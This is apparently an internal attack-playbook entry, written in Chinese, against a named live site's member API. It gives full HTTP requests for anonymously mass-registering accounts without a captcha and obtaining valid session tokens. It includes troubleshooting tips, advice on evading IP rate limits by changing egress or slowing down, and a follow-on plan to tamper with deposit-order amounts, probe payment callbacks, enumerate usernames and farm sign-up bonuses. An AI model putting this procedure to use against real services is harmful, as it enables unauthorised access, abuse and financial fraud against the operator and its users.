# 2g93.cc 会员注册接口验证码闸门未启用 → 零验证码匿名注册直发完整会员会话 token

> 归类：auth-validate control（验证码/人机校验类校验缺失）。配套：同站配置泄露 kb#642（提供 md5Key 来源）。

## 原理

会员侧 API 走多租户网关，`/clientapi/LIVE-MEMBER/noauth/*` 属匿名白名单。注册接口 `POST /clientapi/LIVE-MEMBER/noauth/register` 只要求两个非鉴权业务头（`x-tenant-code`、`x-timestamp`，其余设备头可选），请求体契约仅 `{memberName, password}` —— password 为 `md5(md5Key + 明文口令)`，**不含 captcha / randstr / ticket 任何验证码字段**。服务端配置项 `isVerifi=0` 自证“验证前置”未启用：滑块组件（`captchaIds="1"`，自研滑块）确实挂载且素材可匿名取，但注册链从不触发校验。结果：任意匿名者可脚本化无限注册真实会员账号，并在同一个响应里拿到 memberId / memberAccno / token / imToken —— 即完整可用登录态。

## 前置条件

- 目标 HTTPS 443 公网可达，无需任何账号或凭据
- 已知 `x-tenant-code`（本目标 `2GAMXPJ`；同站前端 env 或 getBaseConfig 均可读）
- 已知 `md5Key`（本目标可匿名取得：`GET /clientapi/LIVE-MEMBER/noauth/tenant/getBaseConfig`、`GET /api/pub/all?paths=env.md5Key`，或 SvelteKit 首页 `window._d("<base64>")` 内联配置解出，见 kb#642）
- `x-timestamp` 为毫秒时间戳（服务端仅做基本时序校验，不要求签名）

## 复现步骤

### 1. 服务端验证码开关自证（匿名，主判据）

```http
GET /clientapi/LIVE-MEMBER/noauth/tenant/getBaseConfig HTTP/1.1
Host: <TARGET>
x-tenant-code: <TENANT>
x-timestamp: <ms>
x-device-id: H5|<32hex>
x-app-version: 2.5.1
x-channel: H5
app-info: {"os":"Android","channel":"ZH9B","clientVersion":"1.0.0"}
lang: zh_CN
```

实测回显（HTTP 200，明文，2574B）：

```json
{"success":true,"code":"200","data":{"tenantCode":"<TENANT>","isVerifi":0,"captchaIds":"1",
 "captchaMap":{"2":"<...>","3":"..."},"tencentCaptchaType":"global",
 "phoneLoginSwitch":0,"invitationCodeRequired":0, ...}}
```

判读：`isVerifi=0` = 不启用验证前置；`captchaIds="1"` = 只声明了自研滑块（NE/腾讯 id 配了但未启用）。这一步就把“验证码是否被强制”从猜测变成服务端自证。

### 2. 滑块素材匿名可取（证明闸门存在但未强制，排除“组件不存在”口径）

```http
GET /clientapi/LIVE-MEMBER/noauth/getCaptcha?key=18888888888 HTTP/1.1
Host: <TARGET>
x-tenant-code: <TENANT>
x-timestamp: <ms>
```

实测：HTTP 200，明文 22868B，`data.small = "data:image/png;base64,iVBORw0KGgo..."`；`key=WEB` → 200 / 26560B。
→ 组件确实挂着，只是注册链没有调用校验，属配置/逻辑绕过而非组件缺失。

### 3. 零验证码注册（核心）

请求体契约来源（前端 chunk）：`let e={password:t.password,memberName:t.memberName}; ... e.password=rt(d.data.md5Key+e.password)` —— **整份 body 没有任何验证码字段**。

```http
POST /clientapi/LIVE-MEMBER/noauth/register HTTP/1.1
Host: <TARGET>
Content-Type: application/json;charset=UTF-8
x-tenant-code: <TENANT>
x-timestamp: <ms>
x-device-id: H5|<32hex>
x-app-version: 2.5.1
x-channel: H5
lang: zh_CN

{"memberName":"<random8>","password":"<md5(md5Key + <PLAINTEXT_PWD>)>"}
```

实测回显（HTTP 200，`response-encrypt: false`，1056B）：

```json
{"success":true,"code":"200","msg":"success","retry":false,"history":false,
 "data":{"memberId":"<MEMBER_ID>","tenantCode":"<TENANT>","memberAccno":"<ACCNO>",
         "memberName":"<random8>","nickname":"<ACCNO>","token":"<REDACTED:member_token>",
         "expiredTime":<ms+24h>,"loginTime":<ms>,"memberType":2,
         "webPublicKey":"<...>","webPrivateKey":"<REDACTED>",
         "imToken":"<REDACTED>","isSecurityQuestion":0,"phone":null,"configKey":"<...>"}}
```

判读：无 captcha/ticket/randstr 参与，`success:true` 且下发 `token`（有效期约 24h，expiredTime−loginTime≈86399968ms）+ `imToken` —— 注册成功即登录成功。

### 4. token 真实生效（正/负对照，必做）

```http
GET /clientapi/LIVE-ACCOUNT/getAccountBalance HTTP/1.1
Host: <TARGET>
x-tenant-code: <TENANT>
x-timestamp: <ms>
x-auth-token: <REDACTED:member_token>
```

- 带 token → HTTP 200，`response-encrypt: true`，len=532（SM4 密文，已进入业务层按该身份取账户数据）
- 不带 token 的同一路由 → HTTP 200 业务体 `{"code":"403","history":false,"msg":"109","retry":true,"success":false}`

同批验证：`GET /clientapi/LIVE-ACCOUNT/getAccount` → 200 enc:true / 3296B；`GET /clientapi/LIVE-MEMBER/getAppMember` → 200 enc:true / 3604B。
→ 该 token 是真实登录态，不是装饰字段。

## 判据汇总

| 观察 | 结论 |
|---|---|
| getBaseConfig `isVerifi=0` | 服务端自证验证码未启用（先手证据，先跑这一发） |
| getCaptcha 匿名 200 + PNG | 滑块组件存在，绕过属配置/逻辑层面 |
| register 无 captcha 字段即 200 success + token | 验证码校验缺失，可脚本化批量注册 |
| 带 token 200 enc:true / 不带 403·109 | token 真实生效，登录态成立 |

## 失败时的常见原因

- **返回口令/参数类业务错误**：password 不是 `md5(md5Key+明文)`（注意不是 md5(明文)、也不是 md5(明文+key)）；md5Key 取错租户版本亦同
- **返回 403 / 109 或空 data**：漏了 `x-tenant-code` 或 `x-timestamp`；tenant code 与站点不匹配
- **返回“验证码不能为空”**：该实例 `isVerifi=1` 或注册链被加固 —— 先重跑步骤 1 确认开关，再判断是否需真过滑块（另案）
- **注册成功但后续接口全 403**：把 `token` 值放错位置（应为头 `x-auth-token`，不是 `Authorization: Bearer`）
- **批量注册被挡**：配置中 `ipRegistNum/ipLoginNum=50` 是主要限速，换出口或降速；不是验证码生效
- **响应是乱码/密文**：`response-encrypt: true` 的接口需按站点 SM4 口径解密，注册接口本身是明文（false）

## 影响与后续打法

- 该注册链是“验证者可控账号”的唯一入口，直接消除伪造入金类目标「需真实登录 token」的前置门槛：每个新号立即具备 LIVE-ACCOUNT（余额/账变/充值下单）与 LIVE-MEMBER（资料/IM）业务接口访问权。
- 后续可接：充值下单接口参数与金额篡改、支付回调/验签材料比对、订单状态机与账变接口读写面探测（用本条目产出的自有账号，最小样本、只读优先）。
- 无限注册本身也可作为 username/accno 枚举与“注册即送”类活动薅取的放大器。

## 留档（原始执行）

`/root/artex/data/tasks/171/i31786/{api.py,hdr.sh,basecfg.json,verify.py,creds_try.txt,last_body.bin,last_hdr.txt}`（脚本与逐发原始报文；本条目已按要求脱敏 md5Key / token / memberId / 私钥 / 明文口令）